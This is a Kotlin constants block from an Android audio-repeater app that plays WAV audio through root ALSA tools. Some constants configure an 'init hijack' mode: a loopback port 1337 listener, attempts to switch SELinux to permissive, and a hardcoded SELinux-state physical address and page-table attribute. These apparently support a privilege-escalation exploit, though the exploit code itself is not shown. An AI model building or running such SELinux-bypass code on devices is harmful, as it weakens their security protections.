private const val PERSISTED_PLAYLIST_INIT_HIJACK = "direct-alsa-init-hijack"
private const val PERSISTED_PLAYLIST_LOW_LATENCY = "low-latency"
private const val PERSISTED_PLAYLIST_ROUTE_ASSIST = "route-assist"
private const val PERSISTED_PLAYLIST_PCM_DEVICE = "pcm-device"
private const val PERSISTED_PLAYLIST_RECORD_UNPROCESSED = "record-unprocessed"
private const val PERSISTED_PLAYLIST_DISABLED_PATHS = "disabled-paths"
private const val ROOT_ALSA_CACHE_DIRECTORY_NAME = "root-alsa"
private const val ROOT_ALSA_RUNTIME_DIRECTORY = "/data/local/tmp/audiorepeater_alsa"
private const val ROOT_ALSA_TINYPLAY_PATH =
    "$ROOT_ALSA_RUNTIME_DIRECTORY/tinyplay_pcm_write"
private const val ROOT_ALSA_TINYPLAY_SHA256 =
    "a4c29d738c76e73c32b4ac7940de5a72974128c14f6a44aacdf9e82e2b8cf785"
private const val ROOT_ALSA_ROUTE_STARTUP_MILLIS = 750L
private const val ROOT_ALSA_PROOF_TAIL_MILLIS = 150L
private const val ROOT_ALSA_SHORT_COMPLETION_MAX_ATTEMPTS = 2
private const val ROOT_ALSA_SHORT_COMPLETION_RETRY_DELAY_MILLIS = 150L
private const val ROOT_ALSA_PCM_OPEN_RETRY_DELAY_MILLIS = 500L
private const val ROOT_ALSA_ROUTE_THREAD_JOIN_MILLIS = 1_000L
private const val ROOT_ALSA_PROCESS_TIMEOUT_SECONDS = 300L
private const val ROOT_ALSA_CLEANUP_TIMEOUT_SECONDS = 5L
private const val INIT_HIJACK_WORKDIR_NAME = "init-hijack"
private const val INIT_HIJACK_LOOPBACK_HOST = "127.0.0.1"
private const val INIT_HIJACK_LISTEN_PORT = 1337
private const val INIT_HIJACK_LISTEN_BACKLOG = 8
private const val INIT_HIJACK_MAX_ACCEPTS = 3
private const val INIT_HIJACK_PERMISSIVE_ATTEMPTS = 2
private const val INIT_HIJACK_PERMISSIVE_TIMEOUT_MILLIS = 120_000L
private const val INIT_HIJACK_PERMISSIVE_POLL_MILLIS = 2_000L
private const val INIT_HIJACK_COMMAND_TIMEOUT_MILLIS = 30_000
private const val INIT_HIJACK_ID_PROBE_TIMEOUT_MILLIS = 15_000
private const val INIT_HIJACK_TINYPLAY_TIMEOUT_MILLIS = 600_000
private const val INIT_HIJACK_ACCEPT_TIMEOUT_MILLIS = 180_000L
private const val INIT_HIJACK_ACCEPT_POLL_MILLIS = 2_000
private const val INIT_HIJACK_S34_ATTEMPTS = 3
private const val INIT_HIJACK_SELINUX_STATE_PHYS_HEX = "82eb33b8"
private const val INIT_HIJACK_PTE_ATTR_INDEX_HEX = "4"
private const val WAV_UINT32_MAX = 0xffffffffL
private const val DOCUMENT_PICKER_SHOW_ADVANCED_EXTRA = "android.provider.extra.SHOW_ADVANCED"
private const val WAV_CHUNK_HEADER_SIZE = 8
private const val WAV_MIN_FMT_CHUNK_SIZE = 16L
private const val WAV_EXTENSIBLE_FMT_CHUNK_SIZE = 40L
private const val WAV_EXTENSIBLE_MIN_EXTENSION_SIZE = 22
private const val WAV_FORMAT_PCM = 1
private const val WAV_FORMAT_IEEE_FLOAT = 3
private const val WAV_FORMAT_EXTENSIBLE = 0xfffe
private const val WAV_CHANNEL_MASK_MONO = 0x4
private const val WAV_CHANNEL_MASK_STEREO = 0x3

private val WAV_SUBFORMAT_GUID_TAIL = byteArrayOf(
    0x00,
    0x00,
    0x00,
    0x00,
    0x10,
    0x00,
    0x80.toByte(),
    0x00,
    0x00,
    0xaa.toByte(),
    0x00,
    0x38,
    0x9b.toByte(),
    0x71
)

private const val WAV_PICKER_BASE_MIME_TYPE = "audio/*"

private val WAV_PICKER_MIME_TYPES = arrayOf(
    "audio/wav",
    "audio/x-wav",
    "audio/wave",
    "audio/vnd.wave",
    "audio/*"
)
